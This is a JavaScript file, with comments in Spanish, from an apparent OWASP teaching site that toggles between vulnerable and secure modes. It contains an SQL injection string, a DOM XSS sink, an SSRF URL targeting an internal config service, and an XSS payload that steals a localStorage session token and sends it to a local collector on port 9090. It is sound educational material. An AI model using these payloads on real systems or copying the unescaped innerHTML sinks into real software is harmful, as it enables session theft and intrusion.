// Lógica de las demostraciones (Acceso, Muro y Perfil).
// La sesión y su token se administran en sesion.js. Aquí el login la crea y el XSS roba su token.

const $ = (sel) => document.querySelector(sel);
function esc(t) {
  return String(t).replace(/&/g, '&amp;').replace(/</g, '&lt;')
                  .replace(/>/g, '&gt;').replace(/"/g, '&quot;');
}
const modos = { login: 'vulnerable', muro: 'vulnerable', perfil: 'vulnerable' };
let usuarioActual = null;
const AVATAR_POR_DEFECTO = $('#perfil-avatar').src;

// ---- Paneles de las demostraciones ----
function activarPanel(nombre) {
  const tab = document.querySelector('.tab[data-panel="' + nombre + '"]');
  if (!tab) return false;
  document.querySelectorAll('.tab').forEach((x) => x.classList.remove('activa'));
  document.querySelectorAll('.panel').forEach((p) => p.classList.add('oculto'));
  tab.classList.add('activa');
  const panel = $('#panel-' + nombre);
  if (panel) panel.classList.remove('oculto');
  if (nombre === 'muro') cargarMuro();
  return true;
}
document.querySelectorAll('.tab').forEach((t) => {
  t.addEventListener('click', () => activarPanel(t.dataset.panel));
});

// Las páginas informativas y el Muro se pueden ver sin sesión. Comentar en el Muro y
// editar el Perfil requieren un usuario con sesión iniciada.
function aplicarAccesoDemos() {
  const hay = !!Sesion.actual();
  // Muro: siempre visible; para comentar se requiere sesión.
  const form = $('#muro-form');
  if (form) {
    form.querySelectorAll('textarea, input, button').forEach((e) => { e.disabled = !hay; });
    form.style.opacity = hay ? '' : '.55';
  }
  // Perfil: corresponde al usuario con sesión, por lo que la requiere.
  const pf = $('#perfil-form'), pb = $('#perfil-bloqueo');
  if (pf && pb) {
    pf.style.display = hay ? '' : 'none';
    pb.innerHTML = hay ? '' : 'Necesitas <a href="#login">iniciar sesión</a> para ver y editar tu perfil.';
  }
  // Acceso: con una sesión activa se oculta el formulario de login.
  const lf = $('#login-form'), la = $('#login-aviso'), s = Sesion.actual();
  if (lf && la) {
    lf.style.display = hay ? 'none' : '';
    la.innerHTML = hay ? 'Ya iniciaste sesión como <b>' + esc(s.nombre || s.usuario) + '</b>. '
      + 'Usa <b>Salir</b> en la esquina superior para cerrar la sesión.' : '';
  }
  // Sin sesión, el formulario vuelve a su estado inicial: se borra el resultado del
  // login anterior y la contraseña, para que no queden mensajes al cerrar sesión.
  if (!hay) {
    const lr = $('#login-res'); if (lr) lr.innerHTML = '';
    const lc = $('#login-contra'); if (lc) lc.value = '';
  }
}
// Abre el panel indicado en el enlace del menú (demostraciones.html#muro, etc.).
function abrirPanelDelHash() {
  const nombre = location.hash.replace('#', '');
  if (nombre && $('#panel-' + nombre)) activarPanel(nombre);
}
addEventListener('hashchange', abrirPanelDelHash);

// ---- Modo vulnerable o seguro ----
// El modo es global para todo el sitio. El interruptor está en el encabezado (sesion.js);
// aquí solo se lee el valor y se reacciona a sus cambios.
function aplicarModoGlobal(m) {
  for (const k in modos) modos[k] = m;
  const pm = $('#panel-muro');
  if (pm && !pm.classList.contains('oculto')) cargarMuro();
  mostrarSaludoDom();   // El saludo de la URL se vuelve a pintar según el modo.
  aplicarExplica(m);    // Muestra la explicación roja (vulnerable) o la verde (mitigada).
}

// Muestra la caja de explicación que corresponde al modo actual.
function aplicarExplica(modo) {
  document.querySelectorAll('.explica').forEach((el) => {
    el.style.display = (el.dataset.modo === modo) ? 'block' : 'none';
  });
}
addEventListener('modo-cambiado', (e) => aplicarModoGlobal(e.detail));

// ---- XSS basado en DOM: saludo leído de la URL ----
// Un script del navegador lee el parámetro ?saludo= de la URL y lo muestra en la página.
// El servidor nunca recibe ese valor, porque solo lo procesa el cliente.
const canalVisor = ('BroadcastChannel' in window) ? new BroadcastChannel('owasp-visor') : null;
function mostrarSaludoDom() {
  const cont = $('#saludo-dom');
  if (!cont) return;
  const q = new URLSearchParams(location.search).get('saludo');
  if (!q) { cont.innerHTML = ''; return; }
  if (modos.muro === 'seguro') {
    // Mitigación: textContent escribe el valor como texto, sin interpretar etiquetas.
    cont.textContent = 'Hola, ' + q;
  } else {
    // Vulnerabilidad: XSS basado en DOM. El valor de la URL se inserta con innerHTML sin
    // escapar, por lo que el navegador ejecuta cualquier etiqueta o script que contenga.
    cont.innerHTML = 'Hola, ' + q;
  }
  // Como el servidor no participa, el aviso al visualizador se envía por un canal del navegador.
  if (/onerror|<script|<img|javascript:/i.test(q) && canalVisor) {
    try { canalVisor.postMessage({ paso: 'DOM', modo: modos.muro, detalle: location.pathname + '?saludo=' + q }); } catch (e) {}
  }
}

// ---- Sesión (definida en sesion.js) ----
// Muestra en el panel Perfil la foto guardada del usuario, o la imagen por defecto.
function mostrarFotoPerfil() {
  const av = $('#perfil-avatar');
  if (!av) return;
  av.onerror = () => { av.onerror = null; av.src = AVATAR_POR_DEFECTO; };
  av.src = Sesion.foto() || AVATAR_POR_DEFECTO;
}
// Cuando cambia la foto, se actualiza el panel Perfil. El muro no se recarga en este punto,
// porque cargarlo equivale a que la víctima lo abre: ejecuta los comentarios y avisa al
// visualizador. El muro se actualiza al abrir su panel.
addEventListener('foto-cambiada', mostrarFotoPerfil);
// La sesión también puede cerrarse desde el botón Salir del encabezado.
addEventListener('sesion-cambiada', actualizarSesion);

function actualizarSesion() {
  const s = Sesion.actual();
  usuarioActual = s ? { usuario: s.usuario, nombre: s.nombre, rol: s.rol } : null;
  const pn = $('#perfil-nombre');
  if (pn) pn.textContent = s ? s.nombre : 'Invitado';
  Sesion.pintar();
  mostrarFotoPerfil();
  pintarMuroSesion();
  aplicarAccesoDemos();
}

// Indica qué sesión está activa, para dejar claro que el XSS roba una sesión real.
function pintarMuroSesion() {
  const el = $('#muro-sesion');
  if (!el) return;
  const s = Sesion.actual();
  if (s) {
    el.innerHTML = 'Sesión activa en el sitio como <b>' + esc(s.usuario) + '</b>. ' +
      'El ataque de abajo roba este token de sesión y lo envía al atacante.';
  } else {
    el.innerHTML = 'No hay sesión activa. Inicia sesión primero en la pestaña Acceso, ' +
      'así el robo de sesión tiene un token real que robar.';
  }
}

// ---- Acceso: inyección SQL y manejo de errores ----
function rellenarInyeccion() {
  $('#login-usuario').value = 'admin';
  $('#login-contra').value = "' OR '1'='1";
}
// Una comilla sin cerrar rompe la consulta vulnerable y provoca un error de SQL (A10).
function rellenarError() {
  $('#login-usuario').value = 'admin';
  $('#login-contra').value = "'";
}
async function enviarLogin() {
  const res = $('#login-res');
  res.innerHTML = '<p class="nota">Enviando</p>';
  try {
    const d = await apiLogin(modos.login, $('#login-usuario').value, $('#login-contra').value);
    let html = '';
    if (d.errorSql) {
      // La consulta falló y el servidor devolvió el detalle técnico de la excepción (A10).
      html += '<div class="aviso malo">La consulta falló y el servidor devolvió el detalle técnico ' +
              '(fuga de información). Con esto el atacante afina su siguiente inyección:</div>' +
              '<pre class="codigo">' + esc(d.errorSql) + '</pre>';
    } else if (d.autenticado) {
      if (modos.login === 'seguro') Sesion.iniciarSeguro(d.entraComo);
      else Sesion.iniciar(d.entraComo);
      actualizarSesion();
      html += '<div class="aviso ' + (modos.login === 'seguro' ? 'bueno' : 'malo') + '">' +
              'Acceso concedido como <b>' + esc(d.entraComo.usuario) + '</b> (rol: ' +
              esc(d.entraComo.rol) + '). ' +
              (modos.login === 'seguro'
                ? 'La sesión se guardó en una cookie <b>HttpOnly</b>: JavaScript no puede leerla, así que el XSS no la roba.'
                : 'La sesión queda iniciada en todo el sitio, mírala en el encabezado de arriba.') +
              '</div>';
    } else if (d.error) {
      // Versión segura ante un fallo: solo se muestra el mensaje genérico y el código de referencia.
      html += '<div class="aviso bueno">' + esc(d.error) + ' (código ' + esc(d.codigo || 'ERR-500') + '). ' +
              'El detalle técnico quedó solo en el registro del servidor.</div>';
    } else {
      html += '<div class="aviso bueno">Acceso denegado. Las credenciales no coinciden.</div>';
    }
    html += '<div class="etiqueta-campo">Consulta ejecutada</div>' +
            '<pre class="codigo">' + esc(d.consultaEjecutada) + '</pre>';
    if (d.parametros) {
      html += '<div class="etiqueta-campo">Parámetros, tratados como dato</div>' +
              '<pre class="codigo">' + esc(JSON.stringify(d.parametros)) + '</pre>';
    }
    res.innerHTML = html;
  } catch (e) {
    res.innerHTML = avisoError(e);
  }
}

// ---- Muro: XSS almacenado y reflejado ----
const PAYLOADS = {
  robar: '<img src=x onerror="new Image().src=\'http://localhost:9090/recolectar?token=\'+encodeURIComponent(localStorage.getItem(\'token\'))+\'&origen=\'+encodeURIComponent(location.href)">'
};
function rellenarPayload(cual) { $('#muro-txt').value = PAYLOADS[cual]; }
// El mismo ataque en el buscador: el servidor refleja el término y se ejecuta (XSS reflejado).
function rellenarBusqueda() { $('#buscar-q').value = PAYLOADS.robar; }
async function publicarComentario() {
  const txt = $('#muro-txt');
  if (!txt.value.trim()) return;
  // El autor es el usuario con la sesión activa.
  const s = Sesion.actual();
  const autor = s ? s.usuario : 'invitado';
  await apiPublicar(autor, txt.value);
  txt.value = '';
  cargarMuro();
}
// Avatar del autor: su foto si tiene una; si no, o si no carga, un círculo con su inicial.
// La URL se asigna con la propiedad src y nunca se inserta como HTML.
function avatarAutor(autor, foto) {
  const ini = document.createElement('span');
  ini.className = 'com-avatar';
  ini.textContent = (String(autor || '?').trim().charAt(0) || '?').toUpperCase();
  if (!foto) return ini;
  const img = document.createElement('img');
  img.className = 'com-avatar';
  img.alt = '';
  img.onerror = () => img.replaceWith(ini);
  img.src = foto;
  return img;
}
// Vulnerabilidad: XSS almacenado. El contenido del comentario se inserta con innerHTML sin
// escapar en el navegador. En modo vulnerable el servidor lo envía tal cual y el código se
// ejecuta; en modo seguro el servidor ya lo envía escapado y se muestra como texto.
function comentarioEl(p) {
  const div = document.createElement('div');
  div.className = 'comentario';
  const cuerpo = document.createElement('div');
  cuerpo.className = 'com-cuerpo';
  cuerpo.innerHTML = '<span class="autor">' + esc(p.autor) + ':</span> ' + p.contenido;
  div.append(avatarAutor(p.autor, p.foto), cuerpo);
  return div;
}
// Cargar el muro equivale a que la víctima lo abre: el servidor avisa al visualizador y, en
// modo vulnerable, el script del comentario se ejecuta. Por eso solo se carga al abrir el
// panel Muro y no al cargar la página.
async function cargarMuro() {
  pintarMuroSesion();
  const cont = $('#muro-lista');
  try {
    const lista = await apiMuro(modos.muro);
    cont.innerHTML = '';
    for (const p of lista) cont.appendChild(comentarioEl(p));
  } catch (e) {
    cont.innerHTML = avisoError(e);
  }
}

// ---- Búsqueda: XSS reflejado ----
// Usa el mismo modo que el Muro.
async function buscar() {
  const res = $('#buscar-res');
  const q = $('#buscar-q').value;
  res.innerHTML = '<p class="nota">Buscando</p>';
  try {
    const d = await apiBuscar(modos.muro, q);
    // Vulnerabilidad: XSS reflejado. d.cabecera contiene el término buscado y se inserta con
    // innerHTML. En modo vulnerable llega sin escapar y el script se ejecuta; en modo seguro
    // llega escapado y es solo texto. d.resultados son los comentarios que coinciden.
    res.innerHTML = '<div class="etiqueta-campo">' + d.cabecera + '</div>';
    if (d.resultados && d.resultados.length) {
      for (const p of d.resultados) res.appendChild(comentarioEl(p));
    } else {
      res.insertAdjacentHTML('beforeend', '<p class="nota">No hay comentarios que coincidan.</p>');
    }
  } catch (e) {
    res.innerHTML = avisoError(e);
  }
}

// XSS reflejado por enlace: si la URL trae ?q=, se llena el buscador y se ejecuta la
// búsqueda sola. Reproduce el ataque real, donde la víctima solo abre un enlace que el
// atacante preparó, con el código ya metido en la URL, sin teclear nada.
function buscarDesdeUrl() {
  const q = new URLSearchParams(location.search).get('q');
  if (q === null) return;
  const inp = $('#buscar-q');
  if (inp) inp.value = q;
  buscar();
}

// ---- Perfil: SSRF ----
function rellenarUrlInterna() { $('#perfil-url').value = 'http://localhost:9000/interno/config'; }
async function enviarFoto() {
  const res = $('#perfil-res');
  const url = $('#perfil-url').value;
  res.innerHTML = '<p class="nota">Pidiendo la dirección</p>';
  try {
    const s = Sesion.actual();
    const usuario = s ? s.usuario : null;
    const d = await apiFoto(modos.perfil, url, usuario);
    let html = '';
    const esFuga = d.contenidoRecibido && d.contenidoRecibido.includes('CONFIGURACION INTERNA');

    if (esFuga) {
      html += '<div class="aviso malo">En lugar de una imagen, el servidor fue a buscar ' +
              'la dirección interna y devolvió su contenido:</div>' +
              '<pre class="codigo">' + esc(d.contenidoRecibido) + '</pre>';
    } else if (d.permitido === false) {
      html += '<div class="aviso bueno">Bloqueado antes de salir: ' + esc(d.motivo) + '</div>';
    } else if (d.error) {
      // El servidor intentó descargar la dirección y falló, por ejemplo con el servicio interno apagado.
      html += '<div class="aviso malo">El servidor intentó descargar la dirección, pero falló: ' + esc(d.error) + '</div>' +
              '<p class="nota">Si usaste la dirección interna, revisa que el servicio interno (9000) esté corriendo.</p>';
    } else {
      // Caso normal: una imagen real. El servidor la guardó y se muestra en el perfil,
      // en el encabezado y junto a los comentarios del muro.
      if (d.guardada) {
        Sesion.ponerFoto(usuario, url);
        html += '<div class="aviso bueno">Foto de perfil guardada. Ya aparece en el encabezado y en el muro.</div>';
      } else {
        html += '<div class="aviso malo">No se pudo guardar la foto: ' + esc(d.motivoNoGuardada || 'motivo desconocido') + '</div>';
      }
    }
    res.innerHTML = html;
  } catch (e) {
    res.innerHTML = avisoError(e);
  }
}

function avisoError(e) {
  return '<div class="aviso malo">No se pudo conectar con el servidor. ' +
         'Revisa que el sitio (8080) esté corriendo. (' + esc(e.message) + ')</div>';
}

// Inicialización. aplicarModoGlobal() ya ejecuta mostrarSaludoDom(), que lee ?saludo= de la
// URL; una segunda llamada enviaría un aviso duplicado al visualizador.
aplicarModoGlobal(localStorage.getItem('modoDemo') || 'vulnerable');
actualizarSesion();   // Aplica las restricciones de Muro y Perfil según la sesión.
abrirPanelDelHash();  // Abre Acceso, Muro o Perfil según el enlace del menú.
// El muro no se carga aquí, sino al abrir su panel.
buscarDesdeUrl();     // Si el enlace trae ?q=, ejecuta la búsqueda (XSS reflejado por enlace).